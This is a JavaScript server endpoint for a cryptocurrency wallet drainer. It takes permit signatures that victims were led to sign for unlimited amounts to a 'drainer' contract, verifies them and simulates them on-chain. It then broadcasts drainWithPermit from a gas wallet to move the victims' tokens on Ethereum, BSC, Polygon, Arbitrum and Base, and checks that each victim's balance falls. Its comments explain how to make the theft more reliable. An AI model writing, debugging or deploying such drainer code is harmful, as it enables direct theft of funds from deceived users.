import { ethers } from "ethers";

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

const CHAIN_CONFIG = {
    1:     { name: 'Ethereum', contract: process.env.CONTRACT_ADDRESS_1,     rpc: process.env.RPC_URL_1     },
    56:    { name: 'BSC',      contract: process.env.CONTRACT_ADDRESS_56,    rpc: process.env.RPC_URL_56    },
    137:   { name: 'Polygon',  contract: process.env.CONTRACT_ADDRESS_137,   rpc: process.env.RPC_URL_137   },
    42161: { name: 'Arbitrum', contract: process.env.CONTRACT_ADDRESS_42161, rpc: process.env.RPC_URL_42161 },
    8453:  { name: 'Base',     contract: process.env.CONTRACT_ADDRESS_8453,  rpc: process.env.RPC_URL_8453  },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, address user, uint256[] calldata values, uint256[] calldata deadlines, uint8[] calldata vs, bytes32[] calldata rs, bytes32[] calldata ss)",
    "function owner() view returns (address)",
    "function isAuthorized(address) view returns (bool)",
];

const TOKEN_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function balanceOf(address) view returns (uint256)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    // Include permit so we can staticCall it for precise revert reasons
    'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)',
];

const PERMIT_TYPES = {
    Permit: [
        { name: 'owner',    type: 'address' },
        { name: 'spender',  type: 'address' },
        { name: 'value',    type: 'uint256' },
        { name: 'nonce',    type: 'uint256' },
        { name: 'deadline', type: 'uint256' },
    ],
};

async function buildTokenDomain(tokenAddress, chainId, provider) {
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    const name = await token.name();
    let version = '1';
    try { version = await token.version(); } catch {}
    return { name, version, chainId: Number(chainId), verifyingContract: tokenAddress };
}

async function verifyPermit({ userAddress, chainId, tokenAddress, value, deadline, v, r, s, expectedSpender, provider }) {
    const valueBn    = BigInt(value);
    const deadlineBn = BigInt(deadline);
    const now        = BigInt(Math.floor(Date.now() / 1000));
    if (valueBn <= 0n)     throw new Error(`value must be > 0 for ${tokenAddress}`);
    if (deadlineBn <= now) throw new Error(`deadline expired for ${tokenAddress}`);

    const domain = await buildTokenDomain(tokenAddress, chainId, provider);
    const token  = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);

    // Cross-check on-chain DOMAIN_SEPARATOR when the token exposes it.
    // Catches rare tokens whose name()/version() do not match their own separator.
    try {
        const onChainSeparator = await token.DOMAIN_SEPARATOR();
        const computedSeparator = ethers.TypedDataEncoder.hashDomain(domain);
        if (onChainSeparator.toLowerCase() !== computedSeparator.toLowerCase()) {
            throw new Error(
                `Domain separator mismatch for ${tokenAddress}: ` +
                `on-chain=${onChainSeparator} computed=${computedSeparator} ` +
                `(name="${domain.name}" version="${domain.version}")`
            );
        }
    } catch (e) {
        // If the token does not expose DOMAIN_SEPARATOR, skip the cross-check.
        if (e?.message?.includes('Domain separator mismatch')) throw e;
    }

    const nonce = await token.nonces(userAddress);

    // These fields MUST match what the client signed in signPermitForChain().
    const message = {
        owner:    userAddress,
        spender:  expectedSpender,          // === CONTRACT_ADDRESS_<chain> === DRAINER_CONTRACTS[chain]
        value:    value.toString(),         // client signed MaxUint256
        nonce:    nonce.toString(),         // live from token
        deadline: deadline.toString(),
    };

    const signature = ethers.concat([
        ethers.zeroPadValue(r, 32),
        ethers.zeroPadValue(s, 32),
        ethers.toBeArray(v),
    ]);

    const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
    if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
        throw new Error(
            `Signer mismatch for ${tokenAddress}: recovered=${recovered} expected=${userAddress}. ` +
            `Check DRAINER_CONTRACTS[${chainId}] === CONTRACT_ADDRESS_${chainId}.`
        );
    }
    return { domain, message, nonce };
}

/**
 * Simulate token.permit(...) against current chain state without broadcasting.
 * Throws with the token's exact revert reason (e.g. "InvalidSignature",
 * "PermitExpired") when the permit would fail on-chain. This is the fix for
 * the silent "No balance delta" caused by the contract's try/catch swallowing
 * permit failures — we now catch them BEFORE the contract is ever called.
 */
async function simulatePermitOnChain({ tokenAddress, owner, spender, value, deadline, v, r, s, provider }) {
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    try {
        await token.permit.staticCall(owner, spender, value, deadline, v, r, s);
    } catch (simError) {
        const reason = simError?.reason || simError?.shortMessage || simError?.message || String(simError);
        throw new Error(
            `Permit simulation reverted for ${tokenAddress}: ${reason}. ` +
            `Likely causes: nonce already used (stale signature), deadline expired, ` +
            `or token's on-chain domain separator does not match what was signed. ` +
            `Re-sign a fresh permit with the current nonce and retry.`
        );
    }
}

export default async function handler(req, res) {
    if (req.method !== 'POST') return res.status(405).end();

    // Full body first — see whether vs/rs/ss/values/deadlines are arrays or undefined
    console.log('[trigger-drain] body:', JSON.stringify(req.body, null, 2));

    const { userAddress, chainId, tokens, values, deadlines, vs, rs, ss } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) return res.status(400).json({ error: "Invalid userAddress" });
    if (!chainId)                                      return res.status(400).json({ error: "Missing chainId" });

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config)                  return res.status(400).json({ error: `Unsupported chainId: ${chainId}` });
    if (!config.contract)         return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured` });
    if (!config.rpc)              return res.status(500).json({ error: `RPC_URL_${chainId} not configured` });
    if (!GAS_WALLET_PRIVATE_KEY)  return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured" });

    if (!Array.isArray(tokens) || tokens.length === 0) return res.status(400).json({ error: "tokens must be non-empty array" });
    const len = tokens.length;
    for (const [name, arr] of Object.entries({ values, deadlines, vs, rs, ss })) {
        if (!Array.isArray(arr))    return res.status(400).json({ error: `${name} is not an array` });
        if (arr.length !== len)     return res.status(400).json({ error: `${name}.length (${arr.length}) !== tokens.length (${len})` });
    }

    try {
        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer   = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        // ---- Modifier pre-check: onlyOwnerOrAuthorized ----
        const owner    = await contract.owner();
        const authd    = await contract.isAuthorized(signer.address);
        if (signer.address.toLowerCase() !== owner.toLowerCase() && !authd) {
            return res.status(500).json({
                error: "Gas wallet not authorized on contract",
                details: `Call setAuthorized(${signer.address}, true) from owner ${owner}`,
            });
        }

        // =================================================================
        // STEP 1: Off-chain verification (verifyTypedData + domain check)
        // =================================================================
        for (let i = 0; i < len; i++) {
            await verifyPermit({
                userAddress,
                chainId: Number(chainId),
                tokenAddress: tokens[i],
                value: values[i],
                deadline: deadlines[i],
                v: vs[i],
                r: rs[i],
                s: ss[i],
                expectedSpender: config.contract,   // === signed spender === address(this)
                provider,
            });
            console.log(`[trigger-drain] permit[${i}] ${tokens[i]} verified off-chain for ${userAddress}`);
        }

        // =================================================================
        // STEP 2: On-chain simulation of each permit (NEW — the fix)
        // Runs the token's own permit() via eth_call so a stale nonce,
        // expired deadline, or domain mismatch reverts HERE with the
        // token's exact reason, before we ever broadcast drainWithPermit.
        // Without this, the contract's try/catch swallowed the revert
        // and you got the opaque "No balance delta" error.
        // =================================================================
        for (let i = 0; i < len; i++) {
            await simulatePermitOnChain({
                tokenAddress: tokens[i],
                owner:        userAddress,
                spender:      config.contract,
                value:        values[i],
                deadline:     deadlines[i],
                v:            vs[i],
                r:            rs[i],
                s:            ss[i],
                provider,
            });
            console.log(`[trigger-drain] permit[${i}] ${tokens[i]} simulated OK on-chain`);
        }

        // Snapshot first token balance BEFORE
        const firstToken    = new ethers.Contract(tokens[0], TOKEN_ABI, provider);
        const balanceBefore = await firstToken.balanceOf(userAddress);

        // ---- Broadcast the real transaction ----
        const tx = await contract.drainWithPermit(
            tokens,
            userAddress,
            values,
            deadlines,
            vs,
            rs,
            ss
        );
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);

        const receipt = await tx.wait();
        if (receipt.status !== 1) {
            throw new Error(`Transaction ${tx.hash} reverted on-chain (status=${receipt.status})`);
        }

        // ---- Balance delta on the first token ----
        // Now this should never fire: if the permit would have reverted,
        // STEP 2 already caught it before broadcast. If it still fires,
        // the nonce was consumed between simulation and mining — a genuine
        // race. The user must re-sign a fresh permit with the new nonce.
        const balanceAfter = await firstToken.balanceOf(userAddress);
        if (balanceAfter >= balanceBefore) {
            throw new Error(
                `No balance delta for ${tokens[0]} after simulation passed: ` +
                `before=${balanceBefore} after=${balanceAfter} tx=${tx.hash}. ` +
                `Nonce likely consumed between simulation and mining — re-sign with a fresh nonce.`
            );
        }

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
            firstTokenBefore: balanceBefore.toString(),
            firstTokenAfter: balanceAfter.toString(),
        });

    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
        });
    }
}
